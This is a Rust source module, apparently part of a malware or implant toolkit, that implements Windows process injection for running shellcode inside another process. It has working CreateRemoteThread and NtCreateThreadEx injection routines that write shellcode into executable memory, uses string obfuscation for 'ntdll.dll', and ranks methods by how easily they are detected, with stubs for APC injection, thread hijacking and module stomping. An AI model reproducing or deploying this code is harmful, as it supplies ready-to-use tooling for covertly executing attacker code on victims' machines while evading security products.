#![cfg(target_os = "windows")]
//! Process Injection Module
//! 
//! This module provides various process injection techniques for Windows.
//! Allows executing shellcode or DLLs in the context of another process.
//!
//! # Techniques
//! - CreateRemoteThread (classic, detectable)
//! - NtCreateThreadEx (native API)
//! - QueueUserAPC (APC injection)
//! - Thread Hijacking (stealthier)
//!
//! # Reference
//! Based on: https://github.com/Whitecat18/Rust-for-Malware-Development/tree/main/Process-Injection

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]

use log::{info, debug, error, warn};

#[cfg(target_os = "windows")]
use std::ffi::CString;
#[cfg(target_os = "windows")]
use std::ptr::null_mut;
#[cfg(target_os = "windows")]
use std::mem::size_of;

#[cfg(target_os = "windows")]
use winapi::{
    shared::minwindef::{DWORD, LPVOID, FALSE},
    shared::ntdef::{NULL, OBJECT_ATTRIBUTES, HANDLE},
    um::{
        errhandlingapi::GetLastError,
        handleapi::CloseHandle,
        libloaderapi::{GetModuleHandleA, GetProcAddress},
        memoryapi::{VirtualAllocEx, VirtualProtectEx, WriteProcessMemory},
        processthreadsapi::{OpenProcess, CreateRemoteThread, GetCurrentProcessId},
        synchapi::WaitForSingleObject,
        tlhelp32::{CreateToolhelp32Snapshot, Process32First, Process32Next, PROCESSENTRY32, TH32CS_SNAPPROCESS},
        winnt::{
            PROCESS_ALL_ACCESS, PROCESS_CREATE_THREAD, PROCESS_VM_OPERATION, 
            PROCESS_VM_WRITE, PROCESS_VM_READ, PAGE_EXECUTE_READWRITE,
            MEM_COMMIT, MEM_RESERVE, PAGE_READWRITE,
        },
    },
};

/// Injection method type
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum InjectionMethod {
    /// Classic CreateRemoteThread (easily detected)
    CreateRemoteThread,
    /// Native API NtCreateThreadEx (slightly harder to detect)
    NtCreateThreadEx,
    /// APC Queue injection (requires alertable state)
    QueueUserAPC,
    /// Thread hijacking (stealthy)
    ThreadHijack,
    /// Module stomping (memory-only)
    ModuleStomping,
}

/// Injection result
#[derive(Debug)]
pub enum InjectionResult {
    /// Successfully injected
    Success,
    /// Injection pending (e.g., APC waiting for alertable state)
    Pending,
    /// Failed with error message
    Failed(String),
    /// Not supported on this platform
    NotSupported,
}

/// Process Injector
pub struct ProcessInjector {
    /// Injection method to use
    method: InjectionMethod,
    /// Whether to use indirect syscalls
    use_indirect_syscalls: bool,
    /// Target process ID (0 = self)
    target_pid: u32,
}

impl ProcessInjector {
    /// Create new process injector
    pub fn new(method: InjectionMethod) -> Self {
        Self {
            method,
            use_indirect_syscalls: false,
            target_pid: 0,
        }
    }

    /// Use indirect syscalls for injection
    pub fn with_indirect_syscalls(mut self) -> Self {
        self.use_indirect_syscalls = true;
        self
    }

    /// Set target process by PID
    pub fn target_pid(mut self, pid: u32) -> Self {
        self.target_pid = pid;
        self
    }

    /// Set target process by name
    #[cfg(target_os = "windows")]
    pub fn target_process(mut self, process_name: &str) -> Result<Self, String> {
        let pid = Self::get_pid_by_name(process_name)?;
        self.target_pid = pid;
        Ok(self)
    }

    /// Get PID by process name
    #[cfg(target_os = "windows")]
    pub fn get_pid_by_name(process_name: &str) -> Result<u32, String> {
        unsafe {
            let mut pe: PROCESSENTRY32 = std::mem::zeroed();
            pe.dwSize = size_of::<PROCESSENTRY32>() as u32;

            let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if snap.is_null() {
                return Err(format!("CreateToolhelp32Snapshot failed: {}", GetLastError()));
            }

            let mut pid = 0;
            let mut result = Process32First(snap, &mut pe) != 0;

            while result {
                let exe_file = CString::from_vec_unchecked(
                    pe.szExeFile
                        .iter()
                        .map(|&f| f as u8)
                        .take_while(|&c| c != 0)
                        .collect::<Vec<u8>>(),
                );

                if exe_file.to_str().unwrap_or("") == process_name {
                    pid = pe.th32ProcessID;
                    break;
                }
                result = Process32Next(snap, &mut pe) != 0;
            }

            CloseHandle(snap);

            if pid == 0 {
                Err(format!("Process '{}' not found", process_name))
            } else {
                Ok(pid)
            }
        }
    }

    /// Inject shellcode into target process
    #[cfg(target_os = "windows")]
    pub fn inject_shellcode(&self, shellcode: &[u8]) -> InjectionResult {
        info!("[Inject] Injecting {} bytes using {:?}", shellcode.len(), self.method);

        match self.method {
            InjectionMethod::CreateRemoteThread => self.inject_crt(shellcode),
            InjectionMethod::NtCreateThreadEx => self.inject_nt_create_thread(shellcode),
            InjectionMethod::QueueUserAPC => self.inject_apc(shellcode),
            InjectionMethod::ThreadHijack => {
                warn!("[Inject] ThreadHijack not implemented");
                InjectionResult::NotSupported
            }
            InjectionMethod::ModuleStomping => {
                warn!("[Inject] ModuleStomping not implemented");
                InjectionResult::NotSupported
            }
        }
    }

    /// Classic CreateRemoteThread injection
    #[cfg(target_os = "windows")]
    fn inject_crt(&self, shellcode: &[u8]) -> InjectionResult {
        unsafe {
            // Open target process
            let h_process = OpenProcess(
                PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
                FALSE,
                self.target_pid,
            );

            if h_process.is_null() {
                return InjectionResult::Failed(format!(
                    "OpenProcess failed: {}", GetLastError()
                ));
            }

            debug!("[Inject] Opened process handle: {:?}", h_process);

            // Allocate memory in target
            let base_addr = VirtualAllocEx(
                h_process,
                null_mut(),
                shellcode.len(),
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE,
            );

            if base_addr.is_null() {
                CloseHandle(h_process);
                return InjectionResult::Failed(format!(
                    "VirtualAllocEx failed: {}", GetLastError()
                ));
            }

            debug!("[Inject] Allocated memory at {:?}", base_addr);

            // Write shellcode
            let mut bytes_written: usize = 0;
            let write_result = WriteProcessMemory(
                h_process,
                base_addr,
                shellcode.as_ptr() as LPVOID,
                shellcode.len(),
                &mut bytes_written,
            );

            if write_result == FALSE {
                CloseHandle(h_process);
                return InjectionResult::Failed(format!(
                    "WriteProcessMemory failed: {}", GetLastError()
                ));
            }

            debug!("[Inject] Wrote {} bytes", bytes_written);

            // Create remote thread
            let h_thread = CreateRemoteThread(
                h_process,
                null_mut(),
                0,
                Some(std::mem::transmute(base_addr)),
                null_mut(),
                0,
                null_mut(),
            );

            if h_thread.is_null() {
                CloseHandle(h_process);
                return InjectionResult::Failed(format!(
                    "CreateRemoteThread failed: {}", GetLastError()
                ));
            }

            info!("[Inject]  Thread created: {:?}", h_thread);

            // Wait for thread (optional)
            WaitForSingleObject(h_thread, 1000);

            CloseHandle(h_thread);
            CloseHandle(h_process);

            InjectionResult::Success
        }
    }

    /// NtCreateThreadEx injection (native API)
    #[cfg(target_os = "windows")]
    fn inject_nt_create_thread(&self, shellcode: &[u8]) -> InjectionResult {
        unsafe {
            // Get NtCreateThreadEx address
            let ntdll = match CString::new(obfstr::obfstr!("ntdll.dll").to_string()) {
                Ok(s) => s,
                Err(_) => return InjectionResult::Failed("CString alloc failed".to_string()),
            };
            let h_ntdll = GetModuleHandleA(ntdll.as_ptr());
            
            if h_ntdll.is_null() {
                return InjectionResult::Failed("ntdll not found".to_string());
            }

            let func_name = match CString::new("NtCreateThreadEx") {
                Ok(s) => s,
                Err(_) => return InjectionResult::Failed("CString alloc failed".to_string()),
            };
            let nt_create_thread_ex = GetProcAddress(h_ntdll, func_name.as_ptr());
            
            if nt_create_thread_ex.is_null() {
                warn!("[Inject] NtCreateThreadEx not found, falling back to CRT");
                return self.inject_crt(shellcode);
            }

            // Open target process
            let h_process = OpenProcess(PROCESS_ALL_ACCESS, FALSE, self.target_pid);
            if h_process.is_null() {
                return InjectionResult::Failed(format!(
                    "OpenProcess failed: {}", GetLastError()
                ));
            }

            // Allocate memory
            let base_addr = VirtualAllocEx(
                h_process,
                null_mut(),
                shellcode.len(),
                MEM_COMMIT | MEM_RESERVE,
                PAGE_READWRITE,
            );

            if base_addr.is_null() {
                CloseHandle(h_process);
                return InjectionResult::Failed("VirtualAllocEx failed".to_string());
            }

            // Write shellcode
            let mut bytes_written: usize = 0;
            WriteProcessMemory(
                h_process,
                base_addr,
                shellcode.as_ptr() as LPVOID,
                shellcode.len(),
                &mut bytes_written,
            );

            // Change protection to RX
            let mut old_protect: DWORD = 0;
            VirtualProtectEx(
                h_process,
                base_addr,
                shellcode.len(),
                PAGE_EXECUTE_READWRITE,
                &mut old_protect,
            );

            // Define NtCreateThreadEx signature
            type NtCreateThreadExFn = unsafe extern "system" fn(
                ThreadHandle: *mut HANDLE,
                DesiredAccess: u32,
                ObjectAttributes: *mut OBJECT_ATTRIBUTES,
                ProcessHandle: HANDLE,
                StartRoutine: LPVOID,
                Argument: LPVOID,
                CreateFlags: u32,
                ZeroBits: usize,
                StackSize: usize,
                MaxStackSize: usize,
                AttributeList: LPVOID,
            ) -> i32;

            let nt_create_thread: NtCreateThreadExFn = std::mem::transmute(nt_create_thread_ex);

            let mut h_thread: HANDLE = null_mut();
            let status = nt_create_thread(
                &mut h_thread,
                0x1FFFFF, // THREAD_ALL_ACCESS
                null_mut(),
                h_process,
                base_addr,
                null_mut(),
                0,
                0,
                0,
                0,
                null_mut(),
            );

            if status != 0 {
                CloseHandle(h_process);
                return InjectionResult::Failed(format!(
                    "NtCreateThreadEx failed: 0x{:X}", status
                ));
            }

            info!("[Inject]  NtCreateThreadEx succeeded");

            WaitForSingleObject(h_thread, 1000);
            CloseHandle(h_thread);
            CloseHandle(h_process);

            InjectionResult::Success
        }
    }

    /// APC Queue injection
    #[cfg(target_os = "windows")]
    fn inject_apc(&self, _shellcode: &[u8]) -> InjectionResult {
        warn!("[Inject] QueueUserAPC not fully implemented");
        // Would need to:
        // 1. Find alertable thread in target
        // 2. Allocate memory
        // 3. Write shellcode
        // 4. QueueUserAPC to that thread
        InjectionResult::NotSupported
    }

    #[cfg(not(target_os = "windows"))]
    pub fn inject_shellcode(&self, _shellcode: &[u8]) -> InjectionResult {
        InjectionResult::NotSupported
    }

    #[cfg(not(target_os = "windows"))]
    pub fn target_process(self, _process_name: &str) -> Result<Self, String> {
        Err("Not supported on this platform".to_string())
    }
}

/// Inject shellcode into a process by name
#[cfg(target_os = "windows")]
pub fn inject_into_process(process_name: &str, shellcode: &[u8]) -> InjectionResult {
    match ProcessInjector::new(InjectionMethod::NtCreateThreadEx)
        .target_process(process_name)
    {
        Ok(injector) => injector.inject_shellcode(shellcode),
        Err(e) => InjectionResult::Failed(e),
    }
}

/// Inject shellcode into process by PID
pub fn inject_into_pid(pid: u32, shellcode: &[u8]) -> InjectionResult {
    ProcessInjector::new(InjectionMethod::NtCreateThreadEx)
        .target_pid(pid)
        .inject_shellcode(shellcode)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_injector_creation() {
        let injector = ProcessInjector::new(InjectionMethod::CreateRemoteThread);
        assert_eq!(injector.method, InjectionMethod::CreateRemoteThread);
    }
}
